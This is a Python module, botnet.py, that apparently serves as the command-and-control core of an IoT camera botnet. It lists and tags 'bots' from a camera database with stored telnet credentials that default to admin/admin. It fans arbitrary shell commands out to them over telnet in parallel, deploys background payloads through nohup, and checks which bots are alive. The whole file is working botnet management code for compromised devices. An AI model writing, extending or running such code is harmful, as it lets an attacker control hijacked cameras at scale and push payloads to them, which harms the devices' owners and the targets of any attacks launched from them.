"""
botnet.py — Multi-bot orchestration engine.

Manages owned hosts as a fleet: tagging, grouping, fan-out command
execution, scheduled tasks, status monitoring.

Public API:
    tag_bot(ip, tags) -> dict
    get_bots(tag=None, status=None) -> list[dict]
    fanout(command, tag=None, ips=None, threads=30, callback=None) -> list[dict]
    deploy_payload(payload_cmd, tag=None, ips=None, ...) -> list[dict]
    health_check(tag=None, ips=None, ...) -> list[dict]
    group_summary() -> dict
"""
from __future__ import annotations

import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

from database import (
    get_all_cameras, get_camera, update_camera_info,
    update_camera_status, log_scan
)
from telnet_client import execute_command as _t_exec

# In-memory tag store (camera table has notes, we extend with tags)
_tags: dict[str, set[str]] = {}  # ip -> set of tags
_tag_lock = threading.Lock()


# =====================================================================
#  Tagging
# =====================================================================
def tag_bot(ip: str, tags: list[str]) -> dict:
    with _tag_lock:
        _tags.setdefault(ip, set()).update(tags)
    update_camera_info(ip, notes=','.join(_tags.get(ip, [])))
    return {'ip': ip, 'tags': list(_tags.get(ip, []))}


def untag_bot(ip: str, tags: list[str]) -> dict:
    with _tag_lock:
        if ip in _tags:
            _tags[ip] -= set(tags)
    return {'ip': ip, 'tags': list(_tags.get(ip, []))}


def get_bot_tags(ip: str) -> list[str]:
    with _tag_lock:
        return list(_tags.get(ip, []))


# =====================================================================
#  Bot listing with filters
# =====================================================================
def get_bots(tag: str = None, status: str = None) -> list[dict]:
    """Return bots (cameras) filtered by tag and/or status."""
    cameras = get_all_cameras()
    out = []
    for cam in cameras:
        ip = cam['ip']
        if status and cam.get('status') != status:
            continue
        if tag:
            with _tag_lock:
                if tag not in _tags.get(ip, set()):
                    continue
        cam['tags'] = list(_tags.get(ip, []))
        out.append(cam)
    return out


def group_summary() -> dict:
    """Return counts per tag."""
    cameras = get_all_cameras()
    groups = {}
    with _tag_lock:
        all_tags = set()
        for tset in _tags.values():
            all_tags.update(tset)
        for t in all_tags:
            groups[t] = sum(1 for c in cameras if t in _tags.get(c['ip'], set()))
    groups['_total'] = len(cameras)
    groups['_online'] = sum(1 for c in cameras if c.get('status') == 'online')
    return groups


# =====================================================================
#  Fan-out command execution
# =====================================================================
def _exec_on(ip, cmd, timeout=15):
    cam = get_camera(ip)
    if not cam:
        return {'ip': ip, 'ok': False, 'output': 'not in DB'}
    user = cam.get('username', 'admin')
    pwd = cam.get('password', 'admin')
    try:
        port = int(cam.get('shell_type', '23') or 23)
    except Exception:
        port = 23
    try:
        out = _t_exec(ip, cmd, user, pwd, port)
        ok = 'ERROR' not in (out or '')[:20]
        return {'ip': ip, 'ok': ok, 'output': (out or '')[:2000]}
    except Exception as e:
        return {'ip': ip, 'ok': False, 'output': str(e)}


def fanout(command: str, tag: str = None, ips: list[str] = None,
           threads: int = 30, timeout: int = 15,
           callback=None) -> list[dict]:
    """Execute command on multiple bots in parallel."""
    targets = ips or [b['ip'] for b in get_bots(tag=tag, status='online')]
    if not targets:
        return []

    results = []
    done = 0
    lock = threading.Lock()

    def _run(ip):
        nonlocal done
        res = _exec_on(ip, command, timeout)
        with lock:
            done += 1
            results.append(res)
        if callback:
            callback('result', {**res, 'done': done, 'total': len(targets)})
        return res

    with ThreadPoolExecutor(max_workers=threads) as pool:
        futs = [pool.submit(_run, ip) for ip in targets]
        for f in as_completed(futs):
            f.result()

    log_scan('botnet', f'{len(targets)} hosts', 'fanout',
             f'{sum(1 for r in results if r["ok"])}/{len(results)} ok', 1)
    if callback:
        callback('done', {'total': len(results),
                          'success': sum(1 for r in results if r['ok'])})
    return results


def deploy_payload(payload_cmd: str, tag: str = None, ips: list[str] = None,
                   threads: int = 20, callback=None) -> list[dict]:
    """Deploy and execute a payload on bots. Wraps fanout with nohup."""
    wrapped = f'nohup sh -c {repr(payload_cmd)} > /dev/null 2>&1 &'
    return fanout(wrapped, tag=tag, ips=ips, threads=threads, callback=callback)


# =====================================================================
#  Health check — ping bots, update status
# =====================================================================
def health_check(tag: str = None, ips: list[str] = None,
                 threads: int = 50, callback=None) -> list[dict]:
    """Run 'echo OK' on each bot to see if it's alive. Updates DB status."""
    targets = ips or [b['ip'] for b in get_bots(tag=tag)]
    if not targets:
        return []

    results = []
    lock = threading.Lock()

    def _check(ip):
        res = _exec_on(ip, 'echo __ALIVE__', timeout=8)
        alive = '__ALIVE__' in (res.get('output') or '')
        status = 'online' if alive else 'offline'
        update_camera_status(ip, status)
        res['alive'] = alive
        with lock:
            results.append(res)
        if callback:
            callback('health', {'ip': ip, 'alive': alive})
        return res

    with ThreadPoolExecutor(max_workers=threads) as pool:
        futs = [pool.submit(_check, ip) for ip in targets]
        for f in as_completed(futs):
            f.result()

    online = sum(1 for r in results if r.get('alive'))
    log_scan('botnet', f'{len(targets)} hosts', 'health_check',
             f'{online}/{len(results)} alive', 1)
    if callback:
        callback('health_done', {'total': len(results), 'online': online})
    return results


if __name__ == '__main__':
    import sys
    if len(sys.argv) < 2:
        print('usage: botnet.py fanout <command> [tag]')
        print('       botnet.py health [tag]')
        print('       botnet.py tag <ip> <tag1,tag2,...>')
        sys.exit(1)
    action = sys.argv[1]
    if action == 'fanout':
        cmd = sys.argv[2]
        tag = sys.argv[3] if len(sys.argv) > 3 else None
        for r in fanout(cmd, tag=tag, callback=lambda t, d: print(f'[{t}] {d}')):
            print(f"  {r['ip']}: {'OK' if r['ok'] else 'FAIL'} — {r['output'][:100]}")
    elif action == 'health':
        tag = sys.argv[2] if len(sys.argv) > 2 else None
        health_check(tag=tag, callback=lambda t, d: print(f'[{t}] {d}'))
    elif action == 'tag':
        ip = sys.argv[2]
        tags = sys.argv[3].split(',')
        print(tag_bot(ip, tags))
